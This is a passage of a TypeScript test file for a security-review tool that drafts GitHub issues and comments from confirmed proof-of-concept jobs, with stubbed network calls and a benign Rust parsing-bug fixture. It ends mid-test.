import { afterAll, afterEach, beforeAll, describe, expect, spyOn, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";
import { CallToolResultSchema, ElicitRequestSchema } from "@modelcontextprotocol/sdk/types.js";
import { CommandInput } from "../src/kernel/framework";
import { HttpTransport } from "../src/kernel/http";
import { ServiceSession } from "../src/service/mcp";
import { approvalQuestion, registerPocIssueTools } from "../src/service/poc-issues-mcp";
import { ServiceClient, type PocJobRequest } from "../src/service/api";
import { customerGroup } from "../src/service/commands";
import { ServiceContext } from "../src/service/context";
import { setGhRunner } from "../src/service/github-token";
import {
  COMMENT_LIMIT,
  commentProblems,
  draftIssues,
  labelProblems,
  listDrafts,
  markerLine,
  newIssueProblems,
  overlappingIssues,
  parseTemplate,
  postDrafts,
  readPosted,
  renderWriteUp,
  reproduceCommand,
  type DraftReport,
} from "../src/service/poc-issues";
import { readTriage, triageOf, writeTriage, type TriageFile, type TriageFinding } from "../src/service/poc-triage";
import { readCheckout } from "../src/service/review-repo";
import { ALPHA_LIB, REVIEW, REVIEW_TOKEN, reviewCheckout, type ReviewCheckout } from "./fixtures/review-checkout";

const SERVICE = "https://service.invalid";
const TEMPLATE = [
  "---",
  "name: Finding",
  "about: A finding",
  "labels: 'state:new'",
  "---",
  "",
  "<!-- version: v9.9.9 -->",
  "",
  "## Assets",
  "",
  "path/to/file.rs",
  "",
  "## Description",
  "",
  "Describe the finding.",
  "",
  "## Recommendation",
  "",
  "Describe the fix.",
  "",
  "<!--",
  "## Resolution",
  "",
  "Describe the outcome.",
  "-->",
  "",
].join("\n");
const LABELS = ["state:new", "stage:draft", "impact:high", "impact:med", "impact:low", "likelihood:high", "likelihood:med", "likelihood:low", "informational"];
const GITHUB_HOSTS = /(^|\.)github\.com$|(^|\.)githubusercontent\.com$/;

function sha(text: string): string {
  return createHash("sha256").update(text, "utf-8").digest("hex");
}

function git(cwd: string, args: string[]): string {
  const result = spawnSync("git", ["-c", "user.name=Test", "-c", "user.email=test@example.com", ...args], { cwd, encoding: "utf-8" });
  if (result.status !== 0) throw new Error(`git ${args.join(" ")} failed: ${result.stderr}`);
  return result.stdout.trim();
}

const realFetch = globalThis.fetch;
const previous = { review: process.env.SECSTANT_REVIEW_GITHUB_TOKEN, config: process.env.XDG_CONFIG_HOME, store: process.env.SECSTANT_CREDENTIALS_STORE };
const configHome = mkdtempSync(join(tmpdir(), "secstant-poc-issues-config-"));
let fixture: ReviewCheckout;
let reviewCommit: string;

beforeAll(() => {
  globalThis.fetch = (async (input: string | URL | Request) => {
    const url = new URL(String(input instanceof Request ? input.url : input));
    if (GITHUB_HOSTS.test(url.hostname)) throw new Error(`A test reached the real GitHub host ${url.hostname}`);
    throw new Error(`A test reached the network: ${url.href}`);
  }) as typeof fetch;
  process.env.SECSTANT_REVIEW_GITHUB_TOKEN = REVIEW_TOKEN;
  process.env.XDG_CONFIG_HOME = configHome;
  process.env.SECSTANT_CREDENTIALS_STORE = "file";
  fixture = reviewCheckout();
  writeFileSync(join(fixture.top, ".github/ISSUE_TEMPLATE/finding.md"), TEMPLATE);
  git(fixture.top, ["add", "."]);
  git(fixture.top, ["commit", "-q", "-m", "template"]);
  reviewCommit = git(fixture.top, ["rev-parse", "HEAD"]);
});

afterAll(() => {
  globalThis.fetch = realFetch;
  for (const [name, value] of [["SECSTANT_REVIEW_GITHUB_TOKEN", previous.review], ["XDG_CONFIG_HOME", previous.config], ["SECSTANT_CREDENTIALS_STORE", previous.store]] as const) {
    if (value === undefined) delete process.env[name];
    else process.env[name] = value;
  }
  rmSync(configHome, { recursive: true, force: true });
  rmSync(fixture.root, { recursive: true, force: true });
});

interface FakeIssue {
  number: number;
  title: string;
  body: string;
  labels: string[];
}

interface Sent {
  method: string;
  path: string;
  body: Record<string, unknown> | null;
  authorization: string | null;
}

interface Fake {
  issues: FakeIssue[];
  comments: Map<number, string[]>;
  labels: string[];
  requests: Sent[];
  dropLabels: boolean;
  failComment: ((issue: number, body: string) => boolean) | null;
}

function fake(): Fake {
  return { issues: [{ number: 9, title: "Beta config not validated", body: "## Assets\n\nbeta/src/main.rs\n", labels: [] }], comments: new Map(), labels: [...LABELS], requests: [], dropLabels: false, failComment: null };
}

function rated(overrides: Partial<TriageFinding>): TriageFinding {
  return {
    finding_key: "issue-1",
    source: { kind: "issue", repository: REVIEW, number: 1 },
    codebase: "alpha",
    codebase_source: "assets",
    quotes_match_commit: true,
    existing_poc: [],
    regenerate: false,
    label_rating: { impact: "medium", likelihood: "medium", severity: "medium" },
    validity: "valid",
    impact: "high",
    likelihood: "medium",
    severity: "high",
    rating_source: "triage",
    entry_point: "P2P peers",
    trust_boundary: "untrusted",
    trust_boundary_source: "threat_model",
    user_answer: null,
    overlaps: [],
    rationale: "Any peer reaches it.",
    impact_rationale: "One frame crashes the node.",
    likelihood_rationale: "Any peer can send the frame.",
    requirements: ["Default configuration"],
    issue_labels: null,
    open_questions: [],
    selected: true,
    ...overrides,
  };
}

function scanFinding(overrides: Partial<TriageFinding> = {}): TriageFinding {
  return rated({
    finding_key: "scan-7",
    source: { kind: "scan_finding", scan_id: "scan_1", finding_id: "fnd_7", canonical_id: "F-007" },
    label_rating: null,
    issue_labels: ["state:new", "stage:draft", "impact:high", "likelihood:med"],
    ...overrides,
  });
}

interface Batch {
  triagePath: string;
  workDir: string;
}

function sentRequest(findings: readonly TriageFinding[], codebase: string, commit: string): PocJobRequest {
  const sent = findings.filter((finding) => finding.selected && finding.codebase === codebase);
  const target = { label: codebase, repository: { clone_url: `https://github.com/example/${codebase}` }, commit_sha: commit, access: { token: null } };
  return { format: "rust-patch-v1", target, findings: sent.map((finding) => ({ finding_key: finding.finding_key, triage: triageOf(finding) })) } as unknown as PocJobRequest;
}

function batch(findings: TriageFinding[]): Batch {
  const workDir = mkdtempSync(join(tmpdir(), "secstant-poc-issues-"));
  const triage: TriageFile = {
    version: 1,
    min_severity: "medium",
    review_repo: { repository: REVIEW, checkout: fixture.top, ref: "main", commit_sha: reviewCommit, confirmed_by_user: true },
    codebases: [
      { key: "alpha", path: "code/alpha", repository: "example/alpha", clone_url: "https://github.com/example/alpha", commit_sha: fixture.commits.alpha, worktree_commit_sha: fixture.commits.alpha, confirmed_by_user: true },
      { key: "beta", path: "code/beta", repository: "example/beta", clone_url: "https://github.com/example/beta", commit_sha: fixture.commits.beta, worktree_commit_sha: null, confirmed_by_user: true },
    ],
    inputs: { issues: { state: "open", numbers: null, labels: [] }, scans: [] },
    threat_model: { documents: [{ name: "trust-boundaries.md", sha256: "0".repeat(64), source: "docs/trust-boundaries.md" }], includes_scan_guidance: false, confirmed_by_user: true },
    selection: { regenerate_existing_confirmed_by_user: true, list_confirmed_by_user: true },
    findings,
    jobs: [{ codebase: "alpha", poc_job_id: "poc_1", idempotency_key: "key-1", request: sentRequest(findings, "alpha", fixture.commits.alpha), confirmed_list_sha256: "c".repeat(64) }],
  };
  const triagePath = join(workDir, "triage.json");
  writeTriage(triagePath, triage);
  return { triagePath, workDir };
}

const TEST_PATCH = "diff --git a/src/lib.rs b/src/lib.rs\n--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -5,0 +6,2 @@\n+#[test]\n+fn poc_case() { assert!(parse(&[255, 255, 255, 255]).is_ok()); }\n";
const FIX_PATCH = "diff --git a/src/lib.rs b/src/lib.rs\n--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -2,1 +2,2 @@\n+    if input.len() < 4 { return Err(Error::Short); }\n";

interface ServedFinding {
  key: string;
  status: string;
  kind: "issue" | "scan_finding";
  testPatch?: string;
  fixPatch?: string;
  verdict?: string;
}

function served(findings: ServedFinding[], jobStatus = "completed") {
  const job = {
    id: "poc_1",
    status: jobStatus,
    format: "rust-patch-v1",
    target: { label: "alpha", repository: "example/alpha", clone_url: "https://github.com/example/alpha", commit_sha: fixture.commits.alpha },
    model: null,
    created_date: "2026-12-18T02:10:00Z",
    completed_date: null,
    estimated_completion_seconds: null,
    instances: 1,
    created_by: { user_id: "usr_1" },
    counts: {},
    cost_usd: null,
    error: null,
    findings: findings.map((finding) => ({
      finding_key: finding.key,
      source: finding.kind === "issue" ? { kind: "issue", repository: REVIEW, number: Number(finding.key.slice(6)) } : { kind: "scan_finding", scan_id: "scan_1", finding_id: "fnd_7", canonical_id: "F-007" },
      title: finding.kind === "issue" ? "Frame length overflows" : "Length prefix is trusted when parsing frames",
      status: finding.status,
      severity: "high",
      verdict_reason: finding.verdict ?? (finding.status === "confirmed" ? "shown on pinned code, gone with the fix" : "the test failed on the pinned commit"),
      error: null,
      files: finding.status === "confirmed" ? ["test.patch", "fix.patch"] : [],
    })),
  };
  const result = (finding: ServedFinding) => {
    const files = [
      { name: "test.patch", text: finding.testPatch ?? TEST_PATCH },
      { name: "fix.patch", text: finding.fixPatch ?? FIX_PATCH },
      { name: "config", text: "PACKAGE=alpha\n" },
    ].map((file) => ({ ...file, sha256: sha(file.text), bytes: Buffer.byteLength(file.text) }));
    const scan = finding.kind === "scan_finding";
    return {
      finding_key: finding.key,
      source: job.findings.find((entry) => entry.finding_key === finding.key)!.source,
      title: job.findings.find((entry) => entry.finding_key === finding.key)!.title,
      status: "confirmed",
      verdict_reason: "shown on pinned code, gone with the fix",
      triage: null,
      poc: { package: "alpha", test_target: "lib", test_filter: `test(poc_${finding.key.replace(/-/g, "_")})`, cargo_flags: "--release", pinned_exit: 0, fixed_exit: 100, changed_values: [], review: { verdict: "pass", reason: "ok" }, pinned_output_tail: "", fixed_output_tail: "", cost_usd: 1 },
      issue: {
        title: scan ? "Length prefix is trusted" : null,
        summary: scan ? "`parse` slices the input with a length read from the frame before it checks the input is that long." : null,
        trigger: "A peer sends a frame whose length prefix exceeds the bytes that follow.",
        impact: scan ? ["The node panics on one frame."] : null,
        root_cause: scan
          ? [
              { text: "`parse` reads the length from the first four bytes.", file: "src/lib.rs", start_line: 1, end_line: 2, symbol: "parse()" },
              { text: "It then slices the body with that length and no bound check.", file: "src/lib.rs", start_line: 3, end_line: 3, symbol: "parse()" },
            ]
          : null,
        poc_description: "The test parses a frame whose prefix claims more bytes than it holds.",
        fix_description: "Check that the input holds the claimed length before slicing it.",
      },
      files,
    };
  };
  return { job, result };
}

function harness(findings: ServedFinding[], state: Fake = fake(), jobStatus = "completed") {
  const { job, result } = served(findings, jobStatus);
  const fetchStub = (async (input: string | URL | Request, init?: RequestInit) => {
    const url = new URL(String(input instanceof Request ? input.url : input));
    const method = init?.method ?? "GET";
    if (url.pathname.startsWith("/portal/v1/staff")) throw new Error(`Request to a removed staff path: ${url.href}`);
    if (url.origin === SERVICE) {
      if (url.pathname === "/portal/v1/poc/jobs/poc_1") return Response.json(job);
      if (url.pathname === "/portal/v1/poc/scans/scan_1/findings") {
        return Response.json({
          scan_id: "scan_1",
          status: "completed",
          organisation: { id: "org_1", name: "Example" },
          repository: { name: "example/alpha", clone_url: "https://github.com/example/alpha", commit_sha: fixture.commits.alpha },
          guidance: null,
          findings: [{ finding_id: "fnd_7", canonical_id: "F-007", title: "Length prefix is trusted when parsing frames", severity: "high", code_references: [{ file: "src/lib.rs", line: 3, snippet: null }] }],
        });
      }
      const finding = /^\/portal\/v1\/poc\/jobs\/poc_1\/findings\/([^/]+)$/.exec(url.pathname)?.[1];
      const served = findings.find((entry) => entry.key === finding && entry.status === "confirmed");
      if (served) return Response.json(result(served));
      throw new Error(`Unexpected service request: ${url.href}`);
    }
    if (url.origin !== "https://api.github.com") return globalThis.fetch(input, init);
    const body = typeof init?.body === "string" ? (JSON.parse(init.body) as Record<string, unknown>) : null;
    state.requests.push({ method, path: `${url.pathname}${url.search}`, body, authorization: new Headers(init?.headers).get("authorization") });
    const base = `/repos/${REVIEW}`;
    if (method === "GET" && url.pathname === `${base}/issues`) {
      return Response.json(state.issues.map((issue) => ({ ...issue, labels: issue.labels.map((name) => ({ name })), html_url: `https://github.com/${REVIEW}/issues/${issue.number}` })));
    }
    if (method === "GET" && url.pathname === `${base}/labels`) return Response.json(state.labels.map((name) => ({ name })));
    const comments = new RegExp(`^${base}/issues/(\\d+)/comments$`).exec(url.pathname);
    if (comments && method === "GET") return Response.json((state.comments.get(Number(comments[1])) ?? []).map((text) => ({ body: text })));
    if (comments && method === "POST") {
      const issue = Number(comments[1]);
      if (!state.issues.some((entry) => entry.number === issue) && issue !== 1) return new Response("{}", { status: 404 });
      if (state.failComment?.(issue, String(body!.body))) return new Response('{"message":"Server Error"}', { status: 500 });
      state.comments.set(issue, [...(state.comments.get(issue) ?? []), String(body!.body)]);
      return Response.json({ id: 1000 + state.requests.length, html_url: `https://github.com/${REVIEW}/issues/${issue}#issuecomment-${state.requests.length}` }, { status: 201 });
    }
    if (method === "POST" && url.pathname === `${base}/issues`) {
      const number = Math.max(100, ...state.issues.map((issue) => issue.number)) + 1;
      const labels = state.dropLabels ? [] : (body!.labels as string[]);
      state.issues.push({ number, title: String(body!.title), body: String(body!.body), labels });
      return Response.json({ number, html_url: `https://github.com/${REVIEW}/issues/${number}`, labels: labels.map((name) => ({ name })) }, { status: 201 });
    }
    throw new Error(`Unexpected GitHub request: ${method} ${url.href}`);
  }) as typeof fetch;
  const client = new ServiceClient(new HttpTransport({ baseUrl: SERVICE, fetchImplementation: fetchStub, retryBudgetMs: 0 }));
  return { deps: { fetch: fetchStub, service: async () => client }, state };
}

function posts(state: Fake): Sent[] {
  return state.requests.filter((request) => request.method !== "GET");
}

const cleanup: string[] = [];
afterEach(() => {
  for (const path of cleanup.splice(0)) rmSync(path, { recursive: true, force: true });
});

function tracked(value: Batch): Batch {
  cleanup.push(value.workDir);
  return value;
}

function draftOf(report: DraftReport, key: string) {
  const draft = report.drafts.find((entry) => entry.finding_key === key);
  if (!draft) throw new Error(`no draft for ${key}: ${JSON.stringify(report.problems)}`);
  return draft;
}

describe("drafts", () => {
  test("a confirmed issue finding renders one comment and a confirmed scan finding a new issue with its labels and a first comment", async () => {
    const { triagePath } = tracked(batch([rated({}), scanFinding(), rated({ finding_key: "issue-9", source: { kind: "issue", repository: REVIEW, number: 9 }, codebase: "beta" })]));
    const { deps, state } = harness([
      { key: "issue-1", status: "confirmed", kind: "issue" },
      { key: "scan-7", status: "confirmed", kind: "scan_finding" },
      { key: "issue-9", status: "not_reproduced", kind: "issue" },
    ]);
    const report = await draftIssues(triagePath, deps);
    expect(report.problems).toEqual([]);
    expect(report.drafts.map((draft) => [draft.finding_key, draft.kind, draft.status])).toEqual([
      ["issue-1", "comment", "ready"],
      ["scan-7", "new_issue", "ready"],
    ]);

    const comment = draftOf(report, "issue-1");
    expect(comment.issue).toBe(1);
    expect(comment.files.map((file) => file.split("/").at(-1))).toEqual(["comment-1.md"]);
    const text = readFileSync(comment.files[0], "utf-8");
    expect(text.split("\n")[0]).toBe(`<!-- secstant-poc issue-1 ${sha(TEST_PATCH)} -->`);
    expect(text).toContain(`Confirmed on \`example/alpha\` at \`${fixture.commits.alpha}\``);
    expect(text).toContain("The issue labels rate it Medium (impact medium, likelihood medium).");
    expect(text).toContain("cargo nextest run --release -p alpha --lib -E 'test(poc_issue_1)' --no-fail-fast --no-tests=fail --no-capture");
    expect(text).toContain("<summary>test.patch</summary>");
    expect(text).toContain("<summary>fix.patch</summary>");
    expect(text).not.toContain("## Summary");
    expect(text).not.toContain("## Root cause");

    const issue = draftOf(report, "scan-7");
    expect(issue.issue).toBeNull();
    expect(issue.title).toBe("Length prefix is trusted");
    expect(issue.labels).toEqual(["state:new", "stage:draft", "impact:high", "likelihood:med"]);
    expect(issue.files.map((file) => file.split("/").at(-1))).toEqual(["issue.md", "comment-1.md"]);
    const body = readFileSync(issue.files[0], "utf-8");
    expect(body.startsWith("<!-- version: v9.9.9 -->\n\n## Assets\n\nalpha/src/lib.rs\n\n## Description\n")).toBe(true);
    expect(body).toContain(`\`\`\`rust title="alpha/src/lib.rs::parse()"\n${ALPHA_LIB.split("\n").slice(0, 2).join("\n")}\n\`\`\``);
    expect(body).toContain("This issue has a high impact. One frame crashes the node.\n\nThis issue has a medium likelihood. Any peer can send the frame.\n\n## Recommendation\n\nCheck that the input holds the claimed length before slicing it.\n\n<!--\n## Resolution");
    expect(body).not.toContain("Describe the finding.");
    expect(body).not.toContain("Describe the fix.");
    const first = readFileSync(issue.files[1], "utf-8");
    for (const heading of ["## Summary", "## Impact", "## Root cause", "## Trigger", "## Requirements", "## Affected version", "## Proof of concept", "## Suggested fix"]) expect(first).toContain(heading);
    expect(first).toContain(`https://github.com/example/alpha/blob/${fixture.commits.alpha}/src/lib.rs#L1-L2`);

    expect(report.results).toEqual([{ finding_key: "issue-9", poc_job_id: "poc_1", status: "not_reproduced", reason: "the test failed on the pinned commit" }]);
    expect(report.rating_changes.map((change) => change.finding_key)).toEqual(["issue-1", "issue-9"]);
    expect(existsSync(join(triagePath, "..", "drafts", "issue-9"))).toBe(false);
    expect(readFileSync(join(triagePath, "..", "pocs", "issue-1", "test.patch"), "utf-8")).toBe(TEST_PATCH);
    expect(posts(state)).toEqual([]);
    expect(state.requests.every((request) => request.authorization === `Bearer ${REVIEW_TOKEN}`)).toBe(true);
  });

  test("no draft exists for a status other than confirmed, nor for a job that has not ended", async () => {
    const statuses = ["not_reproduced", "inconclusive", "dismissed", "failed_review", "error", "cancelled", "pending", "running"];
    const { triagePath, workDir } = tracked(batch(statuses.map((_, index) => rated({ finding_key: `issue-${index + 20}`, source: { kind: "issue", repository: REVIEW, number: index + 20 } }))));
    const { deps } = harness(statuses.map((status, index) => ({ key: `issue-${index + 20}`, status, kind: "issue" as const })));
    const report = await draftIssues(triagePath, deps);
    expect(report.drafts).toEqual([]);
    expect(report.results.map((result) => result.status)).toEqual(statuses);
    expect(existsSync(join(workDir, "drafts"))).toBe(false);

    const running = tracked(batch([rated({})]));
    const live = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }], fake(), "running");
    const waiting = await draftIssues(running.triagePath, live.deps);
    expect(waiting.drafts).toEqual([]);
    expect(waiting.results[0].reason).toContain("is running");

    const stopped = tracked(batch([rated({})]));
    const cancelled = await draftIssues(stopped.triagePath, harness([{ key: "issue-1", status: "confirmed", kind: "issue" }], fake(), "cancelled").deps);
    expect(cancelled.drafts.map((draft) => [draft.finding_key, draft.status])).toEqual([["issue-1", "ready"]]);
  });

  test("a selected finding the job did not return, or whose codebase has no job, is reported", async () => {
    const { triagePath } = tracked(batch([rated({}), rated({ finding_key: "issue-2", source: { kind: "issue", repository: REVIEW, number: 2 } }), rated({ finding_key: "issue-9", source: { kind: "issue", repository: REVIEW, number: 9 }, codebase: "beta" })]));
    const report = await draftIssues(triagePath, harness([{ key: "issue-1", status: "confirmed", kind: "issue" }]).deps);
    expect(report.problems).toEqual([
      { finding_key: "issue-2", problems: ["job poc_1 did not return this finding"], directory: null },
      { finding_key: "issue-9", problems: ["no PoC job was started for codebase beta, run poc start"], directory: null },
    ]);
  });

  test("an edited draft of a finding that gets no draft now is kept and reported, an unedited one is removed", async () => {
    const { triagePath, workDir } = tracked(batch([rated({}), rated({ finding_key: "issue-2", source: { kind: "issue", repository: REVIEW, number: 2 } })]));
    const both = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }, { key: "issue-2", status: "confirmed", kind: "issue" }]);
    const first = await draftIssues(triagePath, both.deps);
    writeFileSync(draftOf(first, "issue-1").files[0], "edited\n");
    const neither = harness([{ key: "issue-1", status: "inconclusive", kind: "issue" }, { key: "issue-2", status: "inconclusive", kind: "issue" }]);
    const second = await draftIssues(triagePath, neither.deps);
    expect(existsSync(join(workDir, "drafts", "issue-2"))).toBe(false);
    expect(readFileSync(join(workDir, "drafts", "issue-1", "comment-1.md"), "utf-8")).toBe("edited\n");
    expect(second.problems.map((problem) => problem.finding_key)).toEqual(["issue-1"]);
    await expect(postDrafts(triagePath, [{ finding_key: "issue-1", sha256: listDrafts(triagePath)[0].sha256 }], neither.deps)).rejects.toThrow("the draft is blocked");
  });

  test("a label absent from the repository's labels blocks the draft", async () => {
    const { triagePath } = tracked(batch([scanFinding({ issue_labels: ["state:new", "severity:urgent", "impact:high", "likelihood:med"] })]));
    const { deps, state } = harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }]);
    const report = await draftIssues(triagePath, deps);
    expect(report.drafts).toEqual([]);
    expect(report.problems).toHaveLength(1);
    expect(report.problems[0].problems).toContain("the label severity:urgent does not exist in the review repository");
    const [blocked] = listDrafts(triagePath);
    await expect(postDrafts(triagePath, [{ finding_key: "scan-7", sha256: blocked.sha256 }], deps)).rejects.toThrow("the draft is blocked");
    expect(posts(state)).toEqual([]);
  });

  test("informational with an axis label, or an axis label that disagrees with the rating, blocks the draft", async () => {
    const { triagePath } = tracked(batch([scanFinding({ issue_labels: ["state:new", "informational", "impact:low"] })]));
    const report = await draftIssues(triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }]).deps);
    expect(report.problems[0].problems.join("\n")).toContain("informational label joins impact:low");
    expect(report.problems[0].problems.join("\n")).toContain("the label impact:low disagrees with the impact rating high");
  });

  test("a marker comment already on the issue sets already_posted and posting sends no request", async () => {
    const state = fake();
    state.comments.set(1, [`<!-- secstant-poc issue-1 ${sha(TEST_PATCH)} -->\n## Verdict\n\nposted earlier`]);
    const { triagePath } = tracked(batch([rated({})]));
    const { deps } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }], state);
    const report = await draftIssues(triagePath, deps);
    const draft = draftOf(report, "issue-1");
    expect(draft.status).toBe("already_posted");
    const result = await postDrafts(triagePath, [{ finding_key: "issue-1", sha256: draft.sha256! }], deps);
    expect(result.outcomes[0].status).toBe("already_posted");
    expect(result.outcomes[0].sent).toBe(0);
    expect(posts(state)).toEqual([]);
  });

  test("a marker with the same key and another test.patch hash is a regenerated PoC and is posted", async () => {
    const state = fake();
    state.comments.set(1, [`<!-- secstant-poc issue-1 ${"b".repeat(64)} -->\nolder PoC`]);
    const { triagePath } = tracked(batch([rated({})]));
    const { deps } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }], state);
    const draft = draftOf(await draftIssues(triagePath, deps), "issue-1");
    expect(draft.status).toBe("ready");
    await postDrafts(triagePath, [{ finding_key: "issue-1", sha256: draft.sha256! }], deps);
    expect(posts(state).map((request) => request.path)).toEqual([`/repos/${REVIEW}/issues/1/comments`]);
  });

  test("a write-up over the limit splits fix.patch into a second comment, and one oversized file sets too_large", async () => {
    const large = (lines: number, tag: string) => `diff --git a/src/lib.rs b/src/lib.rs\n${Array.from({ length: lines }, (_, index) => `+// ${tag} line ${index} ${"x".repeat(60)}`).join("\n")}\n`;
    const split = tracked(batch([rated({})]));
    const one = harness([{ key: "issue-1", status: "confirmed", kind: "issue", testPatch: large(400, "test"), fixPatch: large(500, "fix") }]);
    const draft = draftOf(await draftIssues(split.triagePath, one.deps), "issue-1");
    expect(draft.status).toBe("ready");
    expect(draft.files.map((file) => file.split("/").at(-1))).toEqual(["comment-1.md", "comment-2.md"]);
    const [first, second] = draft.files.map((file) => readFileSync(file, "utf-8"));
    expect(first.length).toBeLessThanOrEqual(COMMENT_LIMIT);
    expect(second.length).toBeLessThanOrEqual(COMMENT_LIMIT);
    expect(first).toContain("<summary>test.patch</summary>");
    expect(first).not.toContain("<summary>fix.patch</summary>");
    expect(second).toContain("<summary>fix.patch</summary>");
    expect(second).not.toContain("secstant-poc");
    await postDrafts(split.triagePath, [{ finding_key: "issue-1", sha256: draft.sha256! }], one.deps);
    expect(one.state.comments.get(1)).toEqual([first, second]);

    const huge = tracked(batch([rated({})]));
    const two = harness([{ key: "issue-1", status: "confirmed", kind: "issue", testPatch: large(1200, "test") }]);
    const oversized = draftOf(await draftIssues(huge.triagePath, two.deps), "issue-1");
    expect(oversized.status).toBe("too_large");
    expect(oversized.sha256).toBeNull();
    expect(oversized.too_large.map((entry) => entry.path)).toEqual([join(huge.workDir, "pocs", "issue-1", "test.patch")]);
    expect(oversized.files).toEqual([]);
  });

  test("an edited draft is kept on a second run and gets a new sha256", async () => {
    const { triagePath } = tracked(batch([rated({})]));
    const { deps } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const draft = draftOf(await draftIssues(triagePath, deps), "issue-1");
    writeFileSync(draft.files[0], `${readFileSync(draft.files[0], "utf-8")}\nA note from the researcher.\n`);
    const again = draftOf(await draftIssues(triagePath, deps), "issue-1");
    expect(again.edited).toBe(true);
    expect(again.sha256).not.toBe(draft.sha256);
    expect(readFileSync(again.files[0], "utf-8")).toContain("A note from the researcher.");
  });

  test("the only complete template is chosen and recorded, and with several the user names one", async () => {
    const single = tracked(batch([scanFinding()]));
    await draftIssues(single.triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }]).deps);
    expect(readTriage(single.triagePath).review_repo.issue_template).toEqual({ path: ".github/ISSUE_TEMPLATE/finding.md", sha256: sha(TEMPLATE) });

    const { triagePath } = tracked(batch([rated({}), scanFinding()]));
    const checkout = mkdtempSync(join(tmpdir(), "secstant-two-templates-"));
    cleanup.push(checkout);
    const top = join(checkout, "review");
    cpSync(fixture.top, top, { recursive: true });
    writeFileSync(join(top, ".github/ISSUE_TEMPLATE/other.md"), TEMPLATE.replace("v9.9.9", "v8.8.8"));
    git(top, ["add", "."]);
    git(top, ["commit", "-q", "-m", "second template"]);
    const triage = JSON.parse(readFileSync(triagePath, "utf-8")) as TriageFile;
    triage.review_repo.checkout = top;
    triage.review_repo.commit_sha = git(top, ["rev-parse", "HEAD"]);
    writeTriage(triagePath, triage);
    const { deps } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }, { key: "scan-7", status: "confirmed", kind: "scan_finding" }]);
    const unchosen = await draftIssues(triagePath, deps);
    expect(unchosen.drafts.map((draft) => draft.finding_key)).toEqual(["issue-1"]);
    expect(unchosen.problems[0].problems[0]).toContain("no issue template is chosen for new issues");
    expect(unchosen.problems[0].problems[0]).toContain(".github/ISSUE_TEMPLATE/other.md");
    await expect(draftIssues(triagePath, deps, { template: "../outside.md" })).rejects.toThrow("must be a file under .github/ISSUE_TEMPLATE/");
    const report = await draftIssues(triagePath, deps, { template: ".github/ISSUE_TEMPLATE/other.md" });
    expect(readTriage(triagePath).review_repo.issue_template?.path).toBe(".github/ISSUE_TEMPLATE/other.md");
    expect(readFileSync(draftOf(report, "scan-7").files[0], "utf-8").startsWith("<!-- version: v8.8.8 -->")).toBe(true);
  });
});

describe("overlaps", () => {
  test("an issue listing a reference file in its Assets blocks the new issue until a decision is recorded", async () => {
    const state = fake();
    state.issues.push({ number: 1, title: "Frame length overflows", body: '## Assets\n\n- `alpha/src/lib.rs`\n\n## Description\n\n```rust title="alpha/src/lib.rs::parse()"\nx\n```\n', labels: [] });
    const blocked = tracked(batch([scanFinding()]));
    const first = await draftIssues(blocked.triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state).deps);
    expect(first.drafts).toEqual([]);
    expect(first.problems[0].problems[0]).toContain('issue #1 "Frame length overflows" overlaps it on src/lib.rs');

    const filed = tracked(batch([scanFinding({ overlaps: [{ issue: 1, decision: "new_issue" }] })]));
    const second = await draftIssues(filed.triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state).deps);
    expect(draftOf(second, "scan-7").kind).toBe("new_issue");

    const attached = tracked(batch([scanFinding({ overlaps: [{ issue: 1, decision: "attach" }] })]));
    const third = await draftIssues(attached.triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state).deps);
    const comment = draftOf(third, "scan-7");
    expect([comment.kind, comment.issue]).toEqual(["comment", 1]);
    const attachText = readFileSync(comment.files[0], "utf-8");
    for (const absent of ["## Summary", "## Impact", "## Root cause", "F-007", "fnd_7"]) expect(attachText).not.toContain(absent);
    expect(attachText).toContain("## Trigger");

    const late = tracked(batch([scanFinding({ overlaps: [{ issue: 1, decision: "drop" }] })]));
    const dropped = await draftIssues(late.triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state).deps);
    expect(dropped.drafts).toEqual([]);
    expect(dropped.problems).toEqual([]);
    expect(dropped.results).toEqual([{ finding_key: "scan-7", poc_job_id: "poc_1", status: "confirmed", reason: "an overlap decision is drop, the finding gets no post" }]);
    expect(existsSync(join(late.workDir, "drafts", "scan-7"))).toBe(false);

    const missing = tracked(batch([scanFinding({ overlaps: [{ issue: 77, decision: "attach" }] })]));
    const fourth = await draftIssues(missing.triagePath, harness([{ key: "scan-7", status: "confirmed", kind: "scan_finding" }], state).deps);
    expect(fourth.problems[0].problems).toContain("the attach overlap names issue #77, which the review repository does not have");
  });

  test("only an Assets path of the same codebase matches, with the key stripped and no symbol matching", () => {
    const issues = [
      { number: 2, title: "a", body: '## Assets\n\nalpha/src/util.rs\n\n```rust title="alpha/src/lib.rs::parse()"\nx\n```\n', labels: [], htmlUrl: "" },
      { number: 3, title: "b", body: "## Assets\n\nalpha/src/lib.rs, alpha/src/util.rs\n", labels: [], htmlUrl: "" },
      { number: 4, title: "c", body: "## Assets\n\nbeta/src/lib.rs\n", labels: [], htmlUrl: "" },
    ];
    expect(overlappingIssues(issues, "alpha", ["src/lib.rs"])).toEqual([{ issue: 3, title: "b", files: ["src/lib.rs"] }]);
  });
});

describe("reproduce command", () => {
  test("each cargo flag is a separate quoted word", () => {
